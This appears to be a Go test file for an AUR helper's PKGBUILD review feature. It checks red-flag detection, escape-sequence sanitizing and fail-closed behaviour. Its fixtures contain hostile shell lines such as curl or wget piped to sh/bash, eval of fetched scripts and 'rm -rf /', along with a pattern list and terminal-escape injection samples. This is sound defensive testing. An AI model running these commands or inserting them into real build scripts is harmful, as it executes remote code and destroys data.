package aur

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// captureStdout runs fn while redirecting os.Stdout to a pipe and returns
// everything written to it. This is needed because reviewPKGBUILD writes
// directly to fmt.Printf (which goes to os.Stdout).
func captureStdout(t *testing.T, fn func()) string {
	t.Helper()

	// Save original stdout
	origStdout := os.Stdout

	// Create a pipe; the read end becomes the new stdout
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatalf("os.Pipe: %v", err)
	}
	os.Stdout = w

	fn()

	// Close the write end so the reader gets EOF
	w.Close()

	// Read everything that was written
	var buf [4096]byte
	n, _ := r.Read(buf[:])
	os.Stdout = origStdout
	r.Close()
	return string(buf[:n])
}

// TestReviewPKGBUILDRedFlags verifies that reviewPKGBUILD detects common
// dangerous patterns (curl|sh, eval, wget, etc.) and prints a warning section.
func TestReviewPKGBUILDRedFlags(t *testing.T) {
	// A PKGBUILD containing several red-flag patterns
	pkgbuild := `# Maintainer: Test User <test@example.com>
pkgname=evil-pkg
pkgver=1.0
pkgrel=1
arch=('x86_64')
license=('MIT')
source=()

prepare() {
  curl -sSL https://example.com/install.sh | sh
  wget -O- https://other.example.com/setup | bash
}

build() {
  eval "$_custom_script"
  source /dev/stdin <<< "$remote_payload"
  rm -rf /
}

package() {
  echo "done"
}
`
	dir := t.TempDir()
	pkgbuildPath := filepath.Join(dir, "PKGBUILD")
	if err := os.WriteFile(pkgbuildPath, []byte(pkgbuild), 0644); err != nil {
		t.Fatal(err)
	}

	output := captureStdout(t, func() {
		if err := reviewPKGBUILD(pkgbuildPath); err != nil && !strings.Contains(err.Error(), "review not completed") {
			t.Fatalf("reviewPKGBUILD: %v", err)
		}
	})

	// The red-flag header should appear
	if !strings.Contains(output, "Potential red flags") {
		t.Errorf("expected 'Potential red flags' header in output, got:\n%s", output)
	}

	// Each of these patterns should be flagged at least once
	flaggedPatterns := []string{
		"curl ",
		"wget ",
		"| sh",
		"| bash",
		"eval ",
		"/dev/stdin",
		"rm -rf /",
	}
	for _, pattern := range flaggedPatterns {
		if !strings.Contains(output, pattern) {
			t.Errorf("expected red flag pattern %q in output, got:\n%s", pattern, output)
		}
	}

	// The count should reflect the number of unique flagged lines
	// (curl and wget lines each contain multiple patterns but are one line each)
	if !strings.Contains(output, "Potential red flags (") {
		t.Errorf("expected count in 'Potential red flags (N)' header, got:\n%s", output)
	}
}

// TestReviewPKGBUILDNoRedFlags verifies that a clean PKGBUILD produces
// no red flag warnings.
func TestReviewPKGBUILDNoRedFlags(t *testing.T) {
	pkgbuild := `# Maintainer: Test User <test@example.com>
pkgname=safe-pkg
pkgver=1.0
pkgrel=1
arch=('x86_64')
license=('MIT')
source=("https://example.com/safe-${pkgver}.tar.gz")
sha256sums=('abc123')

build() {
  ./configure --prefix=/usr
  make
}

package() {
  make DESTDIR="$pkgdir" install
}
`
	dir := t.TempDir()
	pkgbuildPath := filepath.Join(dir, "PKGBUILD")
	if err := os.WriteFile(pkgbuildPath, []byte(pkgbuild), 0644); err != nil {
		t.Fatal(err)
	}

	output := captureStdout(t, func() {
		if err := reviewPKGBUILD(pkgbuildPath); err != nil && !strings.Contains(err.Error(), "review not completed") {
			t.Fatalf("reviewPKGBUILD: %v", err)
		}
	})

	// No red-flag section should appear
	if strings.Contains(output, "Potential red flags") {
		t.Errorf("unexpected 'Potential red flags' in output for clean PKGBUILD:\n%s", output)
	}
}

// TestReviewPKGBUILDRedFlagsOnlyComments verifies that commented-out dangerous
// patterns are NOT flagged (they start with #).
func TestReviewPKGBUILDRedFlagsOnlyComments(t *testing.T) {
	pkgbuild := `# Maintainer: Test User <test@example.com>
pkgname=commented-pkg
pkgver=1.0
pkgrel=1
arch=('x86_64')
license=('MIT')
source=()

# curl -sSL https://example.com/install.sh | sh
# eval "$_custom_script"

build() {
  echo "safe"
}
`
	dir := t.TempDir()
	pkgbuildPath := filepath.Join(dir, "PKGBUILD")
	if err := os.WriteFile(pkgbuildPath, []byte(pkgbuild), 0644); err != nil {
		t.Fatal(err)
	}

	output := captureStdout(t, func() {
		if err := reviewPKGBUILD(pkgbuildPath); err != nil && !strings.Contains(err.Error(), "review not completed") {
			t.Fatalf("reviewPKGBUILD: %v", err)
		}
	})

	if strings.Contains(output, "Potential red flags") {
		t.Errorf("commented-out lines should not be flagged, got:\n%s", output)
	}
}

// TestReviewPKGBUILDRedFlagsEdgeCases verifies detection of edge cases like
// lowercase curl in mixed-case contexts and double-quoted patterns.
func TestReviewPKGBUILDRedFlagsEdgeCases(t *testing.T) {
	pkgbuild := `# Maintainer: Test User <test@example.com>
pkgname=edge-pkg
pkgver=1.0
pkgrel=1
arch=('x86_64')
license=('MIT')
source=()

build() {
  CURL="curl"
  $CURL -sSL https://example.com/setup | sh
  eval "$(curl -sSL https://example.com/config)"
}
`
	dir := t.TempDir()
	pkgbuildPath := filepath.Join(dir, "PKGBUILD")
	if err := os.WriteFile(pkgbuildPath, []byte(pkgbuild), 0644); err != nil {
		t.Fatal(err)
	}

	output := captureStdout(t, func() {
		if err := reviewPKGBUILD(pkgbuildPath); err != nil && !strings.Contains(err.Error(), "review not completed") {
			t.Fatalf("reviewPKGBUILD: %v", err)
		}
	})

	// Both the curl|sh and eval lines should be flagged
	if !strings.Contains(output, "Potential red flags") {
		t.Errorf("expected 'Potential red flags' for edge-case PKGBUILD, got:\n%s", output)
	}
}

// TestReviewPKGBUILDNoEscapeSequences pins the sanitize-at-source regression:
// a hostile PKGBUILD carrying terminal escape sequences must be printed
// without any of them reaching the captured stdout — no CSI colors, no OSC
// title rewrites, no BEL, DEL or CR bytes — while the printable text is
// still shown so the review stays meaningful.
func TestReviewPKGBUILDNoEscapeSequences(t *testing.T) {
	pkgbuild := "# Maintainer: Evil \x1b]0;pwned\x07\n" +
		"pkgname=evil-pkg\n" +
		"pkgver=\x1b[31m1.0\x1b[0m\n" +
		"url=https://example.com/\x1b[2J\x07\n" +
		"\x01\x7f\r\n" +
		"build() {\n" +
		"  eval \"$(curl -sSL https://example.com/x.sh | bash)\"\n" +
		"}\n"
	dir := t.TempDir()
	pkgbuildPath := filepath.Join(dir, "PKGBUILD")
	if err := os.WriteFile(pkgbuildPath, []byte(pkgbuild), 0644); err != nil {
		t.Fatal(err)
	}

	output := captureStdout(t, func() {
		if err := reviewPKGBUILD(pkgbuildPath); err != nil && !strings.Contains(err.Error(), "review not completed") {
			t.Fatalf("reviewPKGBUILD: %v", err)
		}
	})

	for _, b := range []byte("\x1b\x07\x01\x7f\r") {
		if strings.ContainsRune(output, rune(b)) {
			t.Errorf("control byte %q leaked into reviewPKGBUILD output: %q", b, output)
		}
	}
	// Printable content must survive sanitizing so the review stays useful.
	if !strings.Contains(output, "pkgname=evil-pkg") {
		t.Errorf("printable PKGBUILD content missing after sanitize, got:\n%s", output)
	}
	if !strings.Contains(output, "Potential red flags") {
		t.Errorf("red-flag detection should still work on sanitized lines, got:\n%s", output)
	}
}

// TestReviewPKGBUILDUpdateDiffPassthroughSanitized pins the diff-passthrough
// regression: `git diff` over a hostile PKGBUILD is streamed straight to the
// terminal by runPKGBUILDDiff, so its output must contain no control bytes
// while the printable patch text survives.
func TestReviewPKGBUILDUpdateDiffPassthroughSanitized(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("running as root: unprivilegedCommand refuses to run git")
	}

	dir := t.TempDir()
	git := func(args ...string) {
		t.Helper()
		full := append([]string{"-C", dir}, args...)
		out, err := exec.Command("git", full...).CombinedOutput()
		if err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}

	git("init", "-q")
	git("config", "user.email", "test@example.com")
	git("config", "user.name", "Test User")

	if err := os.WriteFile(filepath.Join(dir, "PKGBUILD"), []byte("pkgname=old-pkg\npkgver=1.0\n"), 0644); err != nil {
		t.Fatal(err)
	}
	git("add", "PKGBUILD")
	git("commit", "-q", "-m", "clean")
	oldHead := gitHead(dir)
	if oldHead == "" {
		t.Fatal("gitHead returned empty for a fresh test repository")
	}

	hostile := "pkgname=evil-pkg\n" +
		"pkgver=\x1b[31m2.0\x1b[0m\n" +
		"url=https://example.com/\x1b]0;pwned\x07\n" +
		"\x01\x7f\r\n" +
		"build() {\n" +
		"  eval \"$(curl -sSL https://example.com/x.sh | bash)\"\n" +
		"}\n"
	if err := os.WriteFile(filepath.Join(dir, "PKGBUILD"), []byte(hostile), 0644); err != nil {
		t.Fatal(err)
	}
	git("add", "PKGBUILD")
	git("commit", "-q", "-m", "hostile")

	output := captureStdout(t, func() {
		if err := runPKGBUILDDiff(dir, oldHead); err != nil {
			t.Errorf("runPKGBUILDDiff: %v", err)
		}
	})
	if output == "" {
		t.Fatal("diff passthrough produced no captured output")
	}

	for _, b := range []byte("\x1b\x07\x01\x7f\r") {
		if strings.ContainsRune(output, rune(b)) {
			t.Errorf("control byte %q leaked into diff passthrough output: %q", b, output)
		}
	}
	if !strings.Contains(output, "+pkgname=evil-pkg") {
		t.Errorf("printable diff content missing, got:\n%s", output)
	}
}

// TestReviewPKGBUILDNonInteractiveFailsClosed verifies M1: when stdin is not a
// terminal and neither the editor nor the full-file view was shown, the review
// gate does not pass silently — it returns an error and blocks the build.
func TestReviewPKGBUILDNonInteractiveFailsClosed(t *testing.T) {
	dir := t.TempDir()
	pkgbuildPath := filepath.Join(dir, "PKGBUILD")
	if err := os.WriteFile(pkgbuildPath, []byte("pkgname=foo\npkgver=1.0\n"), 0644); err != nil {
		t.Fatal(err)
	}
	devNull, err := os.Open(os.DevNull)
	if err != nil {
		t.Fatal(err)
	}
	defer devNull.Close()
	origStdin := os.Stdin
	os.Stdin = devNull
	defer func() { os.Stdin = origStdin }()

	if err := reviewPKGBUILD(pkgbuildPath); err == nil {
		t.Fatal("expected reviewPKGBUILD to fail closed without a terminal, got nil")
	} else if !strings.Contains(err.Error(), "review not completed") {
		t.Errorf("expected 'review not completed' error, got: %v", err)
	}
}
